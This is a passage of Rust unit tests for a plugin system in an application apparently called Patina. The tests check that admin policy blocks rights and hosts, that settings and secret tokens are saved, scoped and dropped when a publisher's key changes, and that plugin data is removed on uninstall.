        use crate::plugin::net::parse_host_entry;
        use crate::policy::{self, Policy, Server};
        let mut app = net_app(Arc::new(Offline));
        policy::set_policy_for_test(Policy {
            servers: Some(vec![Server::Exact(
                parse_host_entry("other.example").unwrap(),
            )]),
            ..Policy::unrestricted()
        });
        assert_eq!(hosts_of(&app, &Call::Refresh), ["other.example"]);
        // A server the policy does not allow cannot be approved again; revoking works.
        app.plugin_set_host("net", "alarms.example.com", false);
        app.plugin_set_host("net", "alarms.example.com", true);
        let hosts = |app: &App| app.plugins.list[0].installed.grants.hosts.clone();
        assert!(!hosts(&app).contains("alarms.example.com"));
        policy::set_policy_for_test(Policy {
            denied_rights: [Right::Network].into_iter().collect(),
            ..Policy::unrestricted()
        });
        assert!(hosts_of(&app, &Call::Refresh).is_empty());
        app.plugin_set_host("net", "alarms.example.com", true);
        assert!(!hosts(&app).contains("alarms.example.com"));
        policy::set_policy_for_test(Policy::unrestricted());
        app.plugin_set_host("net", "alarms.example.com", true);
        assert!(hosts(&app).contains("alarms.example.com"));
    }

    #[test]
    fn the_policy_keeps_plugins_off() {
        use crate::policy::{self, PluginAccess, Policy};
        policy::set_policy_for_test(Policy {
            plugins: PluginAccess::Off,
            ..Policy::unrestricted()
        });
        let mut app = crate::test_env::app();
        let _ = app.start_plugins(false);
        assert_eq!(app.plugins.off, Some(Off::Policy));
        assert!(!app.plugins.running());
        // The switch "Plugins" does not bring them back.
        assert!(app.settings.plugins.enabled);
        let _ = app.sync_plugins_setting();
        assert_eq!(app.plugins.off, Some(Off::Policy));
    }

    #[test]
    fn denied_items_cannot_be_switched_on() {
        use crate::policy::{self, AllowedPlugin, PluginAccess, Policy};
        let mut app = app_with(&["palette", "status"]);
        app.plugins.list[0]
            .installed
            .grants
            .rights
            .remove(&Right::Status);
        policy::set_policy_for_test(Policy {
            denied_rights: [Right::Status].into_iter().collect(),
            plugins: PluginAccess::Listed(vec![AllowedPlugin {
                name: Some("other".into()),
                key: None,
            }]),
            ..Policy::unrestricted()
        });
        let _ = app.plugin_set_right("demo", Right::Status, true);
        assert!(!app.plugins.list[0].installed.has(Right::Status));
        let _ = app.plugin_set_right("demo", Right::Palette, false);
        assert!(
            !app.plugins.list[0].installed.has(Right::Palette),
            "revoking works"
        );
        app.plugins.list[0].installed.grants.enabled = false;
        let _ = app.plugin_set_enabled("demo", true);
        assert!(!app.plugins.list[0].installed.grants.enabled);
    }

    #[test]
    fn a_switch_that_cannot_be_saved_shows_the_truth() {
        use crate::policy::{self, Policy};
        policy::set_policy_for_test(Policy::unrestricted());
        // The fixture's folder does not exist: its grants.toml cannot be written.
        let mut app = app_with(&["palette"]);
        let _ = app.plugin_set_enabled("demo", false);
        let plugin = &app.plugins.list[0];
        assert!(plugin.installed.grants.enabled, "the switch stays on");
        assert_eq!(plugin.state, State::Running, "and so does the plugin");
        assert!(
            app.notices
                .iter()
                .any(|notice| notice.contains("“demo” could not be switched off")),
            "{:?}",
            app.notices
        );
        // The other way round: a plugin that is off stays off.
        app.notices.clear();
        app.plugins.list[0].installed.grants.enabled = false;
        let _ = app.plugin_set_enabled("demo", true);
        assert!(!app.plugins.list[0].installed.grants.enabled);
        assert!(
            app.notices
                .iter()
                .any(|notice| notice.contains("“demo” could not be switched on")),
            "{:?}",
            app.notices
        );
    }

    #[test]
    fn the_review_starts_without_denied_items() {
        use crate::policy::{self, Policy};
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        let manifest = fixtures::manifest("demo", &["palette", "status"], &["go"]);
        let review = crate::plugin::install::inspect_bytes(
            &fixtures::unsigned(&manifest, fixtures::WASM),
            std::path::Path::new("/x/demo.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        app.plugins.review = Some(review);
        assert!(app.plugin_review_defaults().contains(&Right::Status));
        policy::set_policy_for_test(Policy {
            denied_rights: [Right::Status].into_iter().collect(),
            ..Policy::unrestricted()
        });
        let defaults = app.plugin_review_defaults();
        assert!(!defaults.contains(&Right::Status));
        assert!(defaults.contains(&Right::Palette));
    }

    #[test]
    fn an_update_keeps_a_revoked_low_risk_right_off() {
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        let mut installed = fixtures::installed("demo", &["palette", "snippets"], &["go"]);
        installed.grants.rights.remove(&Right::Snippets);
        app.plugins = Plugins::with(vec![installed], Arc::new(Fake::default()));
        let manifest = fixtures::manifest("demo", &["palette", "snippets", "status"], &["go"]);
        let review = crate::plugin::install::inspect_bytes(
            &fixtures::unsigned(&manifest, fixtures::WASM),
            std::path::Path::new("/x/demo.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        app.plugins.review = Some(review);
        let defaults = app.plugin_review_defaults();
        assert!(!defaults.contains(&Right::Snippets), "revoked: stays off");
        assert!(defaults.contains(&Right::Palette), "granted: stays on");
        assert!(defaults.contains(&Right::Status), "new and low-risk: on");
    }

    /// Settings fields for the plugin `net`: two plain ones and a secret one.
    const FIELDS: &str = "\n[[setting]]\nkey = \"path\"\ntype = \"text\"\nlabel = \"Path\"\ndefault = \"/v1/alarms\"\nrequired = true\n\n[[setting]]\nkey = \"min-count\"\ntype = \"number\"\nlabel = \"From\"\ndefault = 1\nmin = 0\nmax = 10\n\n[[setting]]\nkey = \"ticket\"\ntype = \"secret\"\nlabel = \"Ticket token\"\nheader = \"X-Ticket\"\nhosts = [\"other.example\"]\n";

    fn settings_of(app: &App, call: &Call) -> serde_json::Value {
        let job = app.plugin_job("net", call).expect("a job");
        let request: serde_json::Value = serde_json::from_slice(&job.request).unwrap();
        request["settings"].clone()
    }

    fn values(pairs: &[(&str, crate::plugin::settings::Value)]) -> crate::plugin::settings::Values {
        crate::plugin::settings::Values(
            pairs
                .iter()
                .map(|(key, value)| ((*key).to_owned(), value.clone()))
                .collect(),
        )
    }

    #[test]
    fn settings_saved_while_the_plugins_load_are_read_again_and_a_refused_save_is_told() {
        use super::Startup;
        use crate::plugin::settings::Value;
        let home = crate::test_dir::TempDir::new();
        let dir = crate::test_dir::TempDir::new();
        let manifest = format!("{NET}{FIELDS}");
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed_from(&manifest)],
            Arc::new(Fake::default()),
        );
        app.plugins.config_home = Some(home.path().to_owned());
        app.plugins.data_dir = Some(dir.path().to_owned());
        let _ = app.reload_plugins();
        let first = app.plugins.generation;
        // The load read the old values; then the user saves new ones.
        app.plugin_save_settings("net", values(&[("min-count", Value::Number(4))]));
        let stale = Arc::new(Startup {
            plugins: vec![(fixtures::installed_from(&manifest), Some(Ok(())))],
            ..Startup::default()
        });
        let _ = app.plugin_message(Msg::Loaded(first, stale));
        assert_eq!(app.plugins.generation, first + 1, "loaded again");
        assert_eq!(
            settings_of(&app, &Call::Status),
            serde_json::json!({"path": "/v1/alarms", "min-count": 4}),
            "the saved values stay"
        );
        // A value that is not valid is not saved, and the user is told.
        app.notices.clear();
        app.plugin_save_settings("net", values(&[("min-count", Value::Number(11))]));
        assert_eq!(app.notices.len(), 1, "{:?}", app.notices);
        assert!(app.notices[0].contains("not saved"), "{:?}", app.notices);
    }

    #[test]
    fn a_file_of_another_publisher_does_not_get_the_saved_settings() {
        use crate::plugin::settings::Value;
        use crate::plugin::trust::Trust;
        let home = crate::test_dir::TempDir::new();
        let dir = crate::test_dir::TempDir::new();
        let manifest = format!("{NET}{FIELDS}");
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed_from(&manifest)],
            Arc::new(Fake::default()),
        );
        app.plugins.config_home = Some(home.path().to_owned());
        let path = crate::plugin::settings::values_path(home.path(), "net");
        let review = |trust: Trust| crate::plugin::install::Review {
            trust,
            ..crate::plugin::install::inspect_bytes(
                &fixtures::unsigned(&manifest, &fixtures::echo_wasm()),
                std::path::Path::new("/x/net.patina-plugin"),
                dir.path(),
            )
            .unwrap()
        };
        // The same publisher (or an unsigned update of an unsigned plugin) keeps them.
        for trust in [
            Trust::Known { key: "K1".into() },
            Trust::NewKey { key: "K1".into() },
            Trust::Unsigned { was_signed: false },
        ] {
            assert_eq!(
                app.plugin_values_to_drop(&review(trust.clone())),
                None,
                "{trust:?}"
            );
        }
        // Another key, or unsigned where a signed one was: the values file goes before the
        // install.
        for trust in [
            Trust::Changed {
                old: "K1".into(),
                new: "K2".into(),
            },
            Trust::Unsigned { was_signed: true },
        ] {
            app.plugin_save_settings("net", values(&[("min-count", Value::Number(4))]));
            assert!(path.exists());
            let review = review(trust.clone());
            let drop = app.plugin_values_to_drop(&review);
            assert_eq!(drop.as_deref(), Some(path.as_path()), "{trust:?}");
            let rights = std::collections::BTreeSet::new();
            let none = std::collections::BTreeSet::new();
            let installed = super::install_plugin(
                &review,
                &rights,
                &none,
                &none,
                dir.path(),
                None,
                drop.as_deref(),
            );
            assert_eq!(installed, Ok("net".to_owned()));
            assert!(!path.exists(), "{trust:?}");
        }
    }

    /// What a plugin stored is not handed to a file of another publisher either.
    #[test]
    fn a_file_of_another_publisher_does_not_get_the_store() {
        use crate::plugin::store;
        use crate::plugin::trust::Trust;
        let dir = crate::test_dir::TempDir::new();
        let file = store::dir(dir.path(), "net").join(store::FILE);
        let none = std::collections::BTreeSet::new();
        for (trust, kept) in [
            (Trust::Known { key: "K1".into() }, true),
            (Trust::Unsigned { was_signed: false }, true),
            (
                Trust::Changed {
                    old: "K1".into(),
                    new: "K2".into(),
                },
                false,
            ),
            (Trust::Unsigned { was_signed: true }, false),
        ] {
            let kv = store::open(dir.path(), "net", store::MAX_TOTAL);
            kv.set(b"seen", b"secret".to_vec()).unwrap();
            kv.flush();
            drop(kv);
            let review = crate::plugin::install::Review {
                trust: trust.clone(),
                ..crate::plugin::install::inspect_bytes(
                    &fixtures::unsigned(NET, &fixtures::echo_wasm()),
                    std::path::Path::new("/x/net.patina-plugin"),
                    dir.path(),
                )
                .unwrap()
            };
            let rights = std::collections::BTreeSet::new();
            let installed =
                super::install_plugin(&review, &rights, &none, &none, dir.path(), None, None);
            assert_eq!(installed, Ok("net".to_owned()), "{trust:?}");
            assert_eq!(file.exists(), kept, "{trust:?}");
        }
    }

    #[test]
    fn the_values_of_the_settings_fields_go_into_every_call_and_are_saved_checked() {
        use crate::plugin::settings::Value;
        use std::os::unix::fs::PermissionsExt;
        let home = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed_from(&format!("{NET}{TOKEN}{FIELDS}"))],
            Arc::new(Fake::default()),
        );
        // The defaults until something is saved; the secret field is not among them.
        let defaults = serde_json::json!({"path": "/v1/alarms", "min-count": 1});
        assert_eq!(settings_of(&app, &Call::Status), defaults);
        assert_eq!(settings_of(&app, &Call::Snippets), defaults);
        // The job knows both tokens, each with its own keyring slot.
        let job = app.plugin_job("net", &Call::Status).unwrap();
        let slots: Vec<(SecretRef, String)> = job
            .secrets
            .iter()
            .map(|(which, secret)| (which.clone(), secret.slot.clone()))
            .collect();
        assert_eq!(
            slots,
            [
                (SecretRef::Main, "net".to_owned()),
                (SecretRef::Setting("ticket".into()), "net/ticket".to_owned())
            ]
        );
        assert!(job.settings.is_some(), "the fetched calls get them too");
        // A value that is not valid is not saved (the page never sends one; the app checks).
        app.plugin_save_settings("net", values(&[("path", Value::Text(String::new()))]));
        assert_eq!(settings_of(&app, &Call::Status), defaults);
        app.plugin_save_settings("net", values(&[("min-count", Value::Number(11))]));
        assert_eq!(settings_of(&app, &Call::Status), defaults);
        // Without a config folder they are kept in memory; a missing field gets its default.
        app.plugin_save_settings("net", values(&[("min-count", Value::Number(3))]));
        assert_eq!(
            settings_of(&app, &Call::Status),
            serde_json::json!({"path": "/v1/alarms", "min-count": 3})
        );
        assert!(!app.plugins.list[0].fields.file);
        // With one they go into the values file (600 in a 700 folder) ...
        app.plugins.config_home = Some(home.path().to_owned());
        let saved = values(&[
            ("path", Value::Text("/v2/open".into())),
            ("min-count", Value::Number(5)),
            ("unknown", Value::Switch(true)),
        ]);
        app.plugin_save_settings("net", saved);
        let expected = serde_json::json!({"path": "/v2/open", "min-count": 5});
        assert_eq!(settings_of(&app, &Call::Refresh), expected);
        let path = crate::plugin::settings::values_path(home.path(), "net");
        let mode =
            |path: &std::path::Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&path), 0o600);
        assert_eq!(mode(path.parent().unwrap()), 0o700);
        let text = std::fs::read_to_string(&path).unwrap();
        assert!(text.contains("path = \"/v2/open\""), "{text}");
        assert!(
            !text.contains("unknown") && !text.contains("ticket"),
            "{text}"
        );
        let row = &app.plugin_snapshot().rows[0];
        assert!(row.has_settings_file);
        assert_eq!(row.settings.len(), 3);
        assert_eq!(row.secret_settings.len(), 1);
        assert_eq!(row.secret_settings[0].0, "ticket");
        // ... they stay when the plugins stop and are read again when they load.
        app.stop_plugins();
        assert_eq!(settings_of(&app, &Call::Status), expected);
        let loaded =
            super::Fields::load(&app.plugins.list[0].installed.manifest, Some(home.path()));
        assert_eq!(
            serde_json::Value::Object((*loaded.json.unwrap()).clone()),
            expected
        );
        assert!(loaded.file && loaded.problems.is_empty());
    }

    #[test]
    fn removing_a_plugin_takes_its_settings_and_tokens_only_when_asked() {
        use super::remove_plugin;
        use crate::plugin::secret::{MemoryStore, SecretStore, Token};
        use crate::plugin::settings::{self, Value};
        let home = crate::test_dir::TempDir::new();
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed_from(&format!("{NET}{FIELDS}"))],
            Arc::new(Fake::default()),
        );
        app.plugins.config_home = Some(home.path().to_owned());
        let path = settings::values_path(home.path(), "net");
        // The `[secret]` slot is always among them (an older version may have saved one).
        assert_eq!(
            app.plugin_removal("net", true, true),
            (
                vec!["net".to_owned(), "net/ticket".to_owned()],
                Some(path.clone())
            )
        );
        assert_eq!(app.plugin_removal("net", false, false), (Vec::new(), None));
        let store = MemoryStore::default();
        let fill = || {
            for slot in ["net", "net/ticket", "other/ticket"] {
                store
                    .set(slot, "unsigned", "x", &Token::new("tok3n").unwrap())
                    .unwrap();
            }
            settings::save(&path, "net", &values(&[("min-count", Value::Number(2))])).unwrap();
        };
        let remove = |settings: bool, secrets: bool| {
            let (slots, values) = app.plugin_removal("net", settings, secrets);
            remove_plugin(dir.path(), "net".into(), &store, &slots, values.as_deref())
        };
        let kept = |slot: &str| !store.kept(slot).is_empty();
        fill();
        assert_eq!(remove(false, false), (Ok("net".to_owned()), None));
        assert!(path.exists() && kept("net") && kept("net/ticket"));
        assert_eq!(remove(true, false), (Ok("net".to_owned()), None));
        assert!(!path.exists() && kept("net") && kept("net/ticket"));
        fill();
        assert_eq!(remove(false, true), (Ok("net".to_owned()), None));
        assert!(path.exists() && !kept("net") && !kept("net/ticket"));
        fill();
        assert_eq!(remove(true, true), (Ok("net".to_owned()), None));
        assert!(!path.exists() && !kept("net") && !kept("net/ticket"));
        assert!(kept("other/ticket"), "another plugin's token stays");
        // A migration backup of the settings is the user's copy: Patina never deletes it.
        fill();
        let backup = crate::formats::migration_backup_path(&path, 0, 1);
        std::fs::write(
            &backup,
            "# Settings of the plugin \"net\".\nmin-count = 1\n",
        )
        .unwrap();
        assert_eq!(remove(true, true), (Ok("net".to_owned()), None));
        assert!(!path.exists() && backup.exists());
    }

    #[test]
    fn an_update_keeps_or_drops_each_token_by_itself() {
        use super::{token_kept, tokens_to_forget};
        use crate::plugin::install;
        use crate::plugin::trust::Trust;
        fn token_stays(review: &install::Review, installed: Option<&install::Installed>) -> bool {
            token_kept(review, installed, &SecretRef::Main)
        }
        let dir = crate::test_dir::TempDir::new();
        let review_of = |manifest: &str| {
            let mut review = install::inspect_bytes(
                &fixtures::unsigned(manifest, fixtures::WASM),
                std::path::Path::new("/x/net.patina-plugin"),
                dir.path(),
            )
            .unwrap();
            review.trust = Trust::Known { key: "K".into() };
            review
        };
        let mut installed = fixtures::installed_from(&format!("{NET}{TOKEN}{FIELDS}"));
        installed.key = Some("K".into());
        // The same tokens, the same way, the same key: everything stays.
        let same = review_of(&format!("{NET}{TOKEN}{FIELDS}"));
        assert!(token_stays(&same, Some(&installed)));
        assert!(tokens_to_forget(&same, Some(&installed)).is_empty());
        // The secret field now goes in another header: only its token goes.
        let moved = review_of(&format!(
            "{NET}{TOKEN}{}",
            FIELDS.replace("X-Ticket", "X-Other")
        ));
        assert!(token_stays(&moved, Some(&installed)));
        assert!(!token_kept(
            &moved,
            Some(&installed),
            &SecretRef::Setting("ticket".into())
        ));
        assert_eq!(tokens_to_forget(&moved, Some(&installed)), ["net/ticket"]);
        // The new version has no secret field any more: its old token goes too.
        let dropped = review_of(&format!("{NET}{TOKEN}"));
        assert_eq!(tokens_to_forget(&dropped, Some(&installed)), ["net/ticket"]);
        // Another key, or a first install: every slot is emptied first.
        let mut other = review_of(&format!("{NET}{TOKEN}{FIELDS}"));
        other.trust = Trust::Known { key: "L".into() };
        assert_eq!(
            tokens_to_forget(&other, Some(&installed)),
            ["net", "net/ticket"]
        );
        // A first install signed with a new key: every slot is emptied first.
        let mut first = review_of(&format!("{NET}{TOKEN}{FIELDS}"));
        first.trust = Trust::NewKey { key: "K".into() };
        assert_eq!(tokens_to_forget(&first, None), ["net", "net/ticket"]);
        // Removed with its tokens kept, then installed again with the remembered key: the
        // tokens of the new version stay (a slot only the removed version had is not known
        // any more and stays as the user chose).
        assert!(tokens_to_forget(&same, None).is_empty());
        assert!(token_stays(&same, None));
        assert!(tokens_to_forget(&dropped, None).is_empty());
        // Unsigned or another key after the removal: a new token.
        for trust in [
            Trust::Unsigned { was_signed: true },
            Trust::Changed {
                old: "K".into(),
                new: "L".into(),
            },
        ] {
            let mut again = review_of(&format!("{NET}{TOKEN}{FIELDS}"));
            again.trust = trust;
            assert_eq!(tokens_to_forget(&again, None), ["net", "net/ticket"]);
        }
    }

    #[test]
    fn check_plugin_lists_the_settings_fields_and_gives_their_defaults() {
        let runtime = Runtime::start().unwrap();
        let file = fixtures::unsigned(&format!("{NET}{FIELDS}"), &fixtures::answer_wasm(SHOW));
        let (ok, lines) = check_report(&file, &runtime);
        assert!(ok, "{lines:?}");
        for line in [
            "setting: path “Path” (text, default \"/v1/alarms\")",
            "setting: min-count “From” (number 0..10, default 1)",
            "setting: ticket “Ticket token” (secret in X-Ticket for other.example)",
        ] {
            assert!(lines.iter().any(|seen| seen == line), "{line}: {lines:?}");
        }
        // A request with the token of the secret field to its own server passes, to another
        // server it is refused.
        let ticket = r#"{"fetch":[{"id":"a","url":"https://other.example/t","secret":"ticket"}]}"#;
        let (ok, lines) = check_report(
            &fixtures::unsigned(&format!("{NET}{FIELDS}"), &fixtures::answer_wasm(ticket)),
            &runtime,
        );
        assert!(ok, "{lines:?}");
        let wrong = ticket.replace("other.example", "alarms.example.com");
        let (ok, _) = check_report(
            &fixtures::unsigned(&format!("{NET}{FIELDS}"), &fixtures::answer_wasm(&wrong)),
            &runtime,
        );
        assert!(!ok);
    }
}

#[cfg(test)]
mod store_tests {
    use super::remove_plugin;
    use crate::plugin::secret::MemoryStore;
    use crate::plugin::store;

    /// Removing a plugin removes what it stored; a reinstall starts empty.
    #[test]
    fn removing_a_plugin_removes_its_store() {
        let dir = crate::test_dir::TempDir::new();
        let kv = store::open(dir.path(), "net", store::MAX_TOTAL);
        kv.set(b"filters", b"[1,2]".to_vec()).unwrap();
        kv.flush();
        assert!(store::dir(dir.path(), "net").join(store::FILE).exists());
        assert_eq!(
            remove_plugin(dir.path(), "net".into(), &MemoryStore::missing(), &[], None),
            (Ok("net".to_owned()), None)
        );
        assert!(std::fs::symlink_metadata(store::dir(dir.path(), "net")).is_err());
        let again = store::open(dir.path(), "net", store::MAX_TOTAL);
        assert_eq!(again.get(b"filters"), Ok(None));
    }

    #[test]
    fn closing_the_last_window_writes_what_plugins_stored() {
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        let kv = store::open(dir.path(), "closing", store::MAX_TOTAL);
        kv.set(b"k", b"v".to_vec()).unwrap();
        // The last window: Patina ends, before the delayed write of the store would come.
        let _ = app.drop_acting_window();
        assert!(store::dir(dir.path(), "closing").join(store::FILE).exists());
    }
}
